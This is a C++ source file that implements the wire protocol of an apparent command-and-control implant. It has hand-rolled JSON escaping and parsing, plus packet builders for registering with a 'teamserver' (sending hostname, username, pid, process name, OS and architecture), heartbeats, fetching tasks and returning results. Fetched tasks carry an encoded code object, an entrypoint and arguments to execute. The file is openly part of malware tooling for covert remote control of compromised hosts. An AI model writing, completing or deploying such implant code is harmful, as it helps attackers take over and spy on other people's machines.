// Builds and parses the lightweight JSON-based wire format used by the implant runtime.

#include "protocol.h"

#include <cctype>
#include <stdexcept>

namespace zant::runtime {

namespace {

// Escapes the minimal JSON string subset emitted by this runtime.
std::string json_escape(std::string_view value) {
    std::string out;
    out.reserve(value.size() + 8);
    for (const char ch : value) {
        switch (ch) {
            case '\\':
                out += "\\\\";
                break;
            case '"':
                out += "\\\"";
                break;
            case '\n':
                out += "\\n";
                break;
            case '\r':
                out += "\\r";
                break;
            case '\t':
                out += "\\t";
                break;
            default:
                out.push_back(ch);
                break;
        }
    }
    return out;
}

// Unescapes the same limited JSON subset that `json_escape` produces.
std::string json_unescape(std::string_view value) {
    std::string out;
    out.reserve(value.size());
    for (std::size_t i = 0; i < value.size(); ++i) {
        if (value[i] != '\\') {
            out.push_back(value[i]);
            continue;
        }

        if (i + 1 >= value.size()) {
            throw std::runtime_error("invalid JSON escape");
        }

        const char next = value[++i];
        switch (next) {
            case '\\':
            case '"':
            case '/':
                out.push_back(next);
                break;
            case 'n':
                out.push_back('\n');
                break;
            case 'r':
                out.push_back('\r');
                break;
            case 't':
                out.push_back('\t');
                break;
            default:
                throw std::runtime_error("unsupported JSON escape");
        }
    }
    return out;
}

// Skips insignificant whitespace while hand-parsing JSON.
std::size_t skip_ws(const std::string& json, std::size_t pos) {
    while (pos < json.size() && std::isspace(static_cast<unsigned char>(json[pos])) != 0) {
        ++pos;
    }
    return pos;
}

// Parses one quoted JSON string and advances the caller-owned cursor.
std::string parse_json_string(const std::string& json, std::size_t* cursor) {
    std::size_t pos = skip_ws(json, *cursor);
    if (pos >= json.size() || json[pos] != '"') {
        throw std::runtime_error("expected JSON string");
    }
    ++pos;

    std::string raw;
    while (pos < json.size()) {
        const char ch = json[pos++];
        if (ch == '"') {
            *cursor = pos;
            return json_unescape(raw);
        }
        if (ch == '\\') {
            if (pos >= json.size()) {
                throw std::runtime_error("unterminated JSON escape");
            }
            raw.push_back('\\');
            raw.push_back(json[pos++]);
            continue;
        }
        raw.push_back(ch);
    }

    throw std::runtime_error("unterminated JSON string");
}

// Locates a field name and returns the position of its value.
std::size_t find_key(const std::string& json, std::string_view key, std::size_t start = 0) {
    const std::string needle = "\"" + std::string(key) + "\"";
    auto pos = json.find(needle, start);
    if (pos == std::string::npos) {
        throw std::runtime_error("missing JSON field: " + std::string(key));
    }
    pos += needle.size();
    pos = skip_ws(json, pos);
    if (pos >= json.size() || json[pos] != ':') {
        throw std::runtime_error("invalid JSON field separator");
    }
    return skip_ws(json, pos + 1);
}

std::string extract_string_field(const std::string& json, std::string_view key, std::size_t start = 0) {
    auto pos = find_key(json, key, start);
    return parse_json_string(json, &pos);
}

int extract_int_field(const std::string& json, std::string_view key, std::size_t start = 0) {
    auto pos = find_key(json, key, start);
    const auto end = json.find_first_of(",}", pos);
    if (end == std::string::npos) {
        throw std::runtime_error("unterminated JSON number");
    }
    return std::stoi(json.substr(pos, end - pos));
}

// Extracts the task object array from the fetch-task response payload.
std::vector<std::string> extract_object_array(const std::string& json, std::string_view key) {
    auto pos = find_key(json, key);
    if (pos >= json.size() || json[pos] != '[') {
        throw std::runtime_error("expected JSON array");
    }
    ++pos;

    std::vector<std::string> objects;
    while (true) {
        pos = skip_ws(json, pos);
        if (pos >= json.size()) {
            throw std::runtime_error("unterminated JSON array");
        }
        if (json[pos] == ']') {
            break;
        }
        if (json[pos] != '{') {
            throw std::runtime_error("expected JSON object in array");
        }

        const auto object_start = pos;
        int depth = 0;
        bool in_string = false;
        while (pos < json.size()) {
            const char ch = json[pos];
            if (ch == '"' && (pos == 0 || json[pos - 1] != '\\')) {
                in_string = !in_string;
            } else if (!in_string && ch == '{') {
                ++depth;
            } else if (!in_string && ch == '}') {
                --depth;
                if (depth == 0) {
                    objects.push_back(json.substr(object_start, pos - object_start + 1));
                    ++pos;
                    break;
                }
            }
            ++pos;
        }

        pos = skip_ws(json, pos);
        if (pos < json.size() && json[pos] == ',') {
            ++pos;
        }
    }

    return objects;
}

// Decodes one task object from the server response body.
TaskEnvelope parse_task_object(const std::string& json) {
    TaskEnvelope task{};
    task.task_id = extract_string_field(json, "task_id");
    task.task_type = extract_string_field(json, "task_type");
    task.object_name = extract_string_field(json, "object_name");
    task.entrypoint = extract_string_field(json, "entrypoint");
    task.object_encoding = extract_string_field(json, "object_encoding");
    task.object_data = extract_string_field(json, "object_data");
    task.args_encoding = extract_string_field(json, "args_encoding");
    task.args_data = extract_string_field(json, "args_data");
    return task;
}

// Wraps the JSON payload with the runtime's opcode-prefixed outer envelope.
std::vector<std::uint8_t> build_packet(PacketOpcode opcode, const std::string& clientid, const std::string& payload_json) {
    const std::string outer =
        "{\"clientid\":\"" + json_escape(clientid) +
        "\",\"data\":\"" + json_escape(payload_json) + "\"}";

    std::vector<std::uint8_t> bytes;
    bytes.reserve(1 + outer.size());
    bytes.push_back(static_cast<std::uint8_t>(opcode));
    bytes.insert(bytes.end(), outer.begin(), outer.end());
    return bytes;
}

}  // namespace

/**
 * Serializes a registration payload into an opcode-prefixed packet.
 *
 * @param clientid Runtime identifier stored in the outer packet envelope.
 * @param payload Registration payload to serialize into JSON.
 * @return Opcode-prefixed packet bytes ready for transport.
 */
std::vector<std::uint8_t> build_register_packet(const std::string& clientid, const RegisterPayload& payload) {
    const std::string inner =
        "{\"implant_type\":\"" + json_escape(payload.implant_type) +
        "\",\"protocol_version\":" + std::to_string(payload.protocol_version) +
        ",\"hostname\":\"" + json_escape(payload.hostname) +
        "\",\"username\":\"" + json_escape(payload.username) +
        "\",\"pid\":" + std::to_string(payload.pid) +
        ",\"process_name\":\"" + json_escape(payload.process_name) +
        "\",\"os\":\"" + json_escape(payload.os) +
        "\",\"arch\":\"" + json_escape(payload.arch) + "\"}";
    return build_packet(PacketOpcode::Register, clientid, inner);
}

/**
 * Serializes a heartbeat payload into an opcode-prefixed packet.
 *
 * @param clientid Runtime identifier stored in the outer packet envelope.
 * @param payload Heartbeat payload to serialize into JSON.
 * @return Opcode-prefixed packet bytes ready for transport.
 */
std::vector<std::uint8_t> build_heartbeat_packet(const std::string& clientid, const HeartbeatPayload& payload) {
    const std::string inner =
        "{\"sequence\":" + std::to_string(payload.sequence) +
        ",\"status\":\"" + json_escape(payload.status) + "\"}";
    return build_packet(PacketOpcode::Heartbeat, clientid, inner);
}

/**
 * Serializes a fetch-task payload into an opcode-prefixed packet.
 *
 * @param clientid Runtime identifier stored in the outer packet envelope.
 * @param payload Fetch request describing how many tasks are wanted.
 * @return Opcode-prefixed packet bytes ready for transport.
 */
std::vector<std::uint8_t> build_fetch_task_packet(const std::string& clientid, const FetchTaskRequest& payload) {
    const std::string inner = "{\"want\":" + std::to_string(payload.want) + "}";
    return build_packet(PacketOpcode::FetchTask, clientid, inner);
}

/**
 * Serializes a task-result payload into an opcode-prefixed packet.
 *
 * @param clientid Runtime identifier stored in the outer packet envelope.
 * @param payload Task result payload to serialize into JSON.
 * @return Opcode-prefixed packet bytes ready for transport.
 */
std::vector<std::uint8_t> build_task_result_packet(const std::string& clientid, const TaskResultPayload& payload) {
    const std::string inner =
        "{\"task_id\":\"" + json_escape(payload.task_id) +
        "\",\"status\":\"" + json_escape(payload.status) +
        "\",\"result_encoding\":\"" + json_escape(payload.result_encoding) +
        "\",\"result_data\":\"" + json_escape(payload.result_data) + "\"}";
    return build_packet(PacketOpcode::TaskResult, clientid, inner);
}

/**
 * Parses the common outer packet envelope.
 *
 * @param packet_bytes Opcode-prefixed bytes received from the transport layer.
 * @return Parsed outer packet fields and decoded JSON payload string.
 */
ParsedPacket parse_packet(const std::vector<std::uint8_t>& packet_bytes) {
    if (packet_bytes.empty()) {
        throw std::runtime_error("packet buffer is empty");
    }

    ParsedPacket packet{};
    packet.opcode = static_cast<PacketOpcode>(packet_bytes[0]);
    const std::string outer(packet_bytes.begin() + 1, packet_bytes.end());
    packet.clientid = extract_string_field(outer, "clientid");
    packet.data_json = extract_string_field(outer, "data");
    return packet;
}

/**
 * Parses a register response packet and validates the success payload.
 *
 * @param packet_bytes Opcode-prefixed register response bytes from the teamserver.
 * @return Parsed register response containing the assigned client identifier.
 */
RegisterResponse parse_register_response(const std::vector<std::uint8_t>& packet_bytes) {
    const auto packet = parse_packet(packet_bytes);
    if (packet.opcode != PacketOpcode::Register) {
        throw std::runtime_error("unexpected opcode in register response");
    }

    if (extract_string_field(packet.data_json, "status") != "ok") {
        throw std::runtime_error("registration was not accepted");
    }

    RegisterResponse response{};
    response.clientid = extract_string_field(packet.data_json, "clientid");
    return response;
}

/**
 * Parses a fetch-task response and extracts queued tasks.
 *
 * @param packet_bytes Opcode-prefixed fetch-task response bytes from the teamserver.
 * @return Parsed fetch-task response containing zero or more task envelopes.
 */
FetchTaskResponse parse_fetch_task_response(const std::vector<std::uint8_t>& packet_bytes) {
    const auto packet = parse_packet(packet_bytes);
    if (packet.opcode != PacketOpcode::FetchTask) {
        throw std::runtime_error("unexpected opcode in fetch task response");
    }

    FetchTaskResponse response{};
    for (const auto& object_json : extract_object_array(packet.data_json, "tasks")) {
        response.tasks.push_back(parse_task_object(object_json));
    }
    return response;
}

}  // namespace zant::runtime
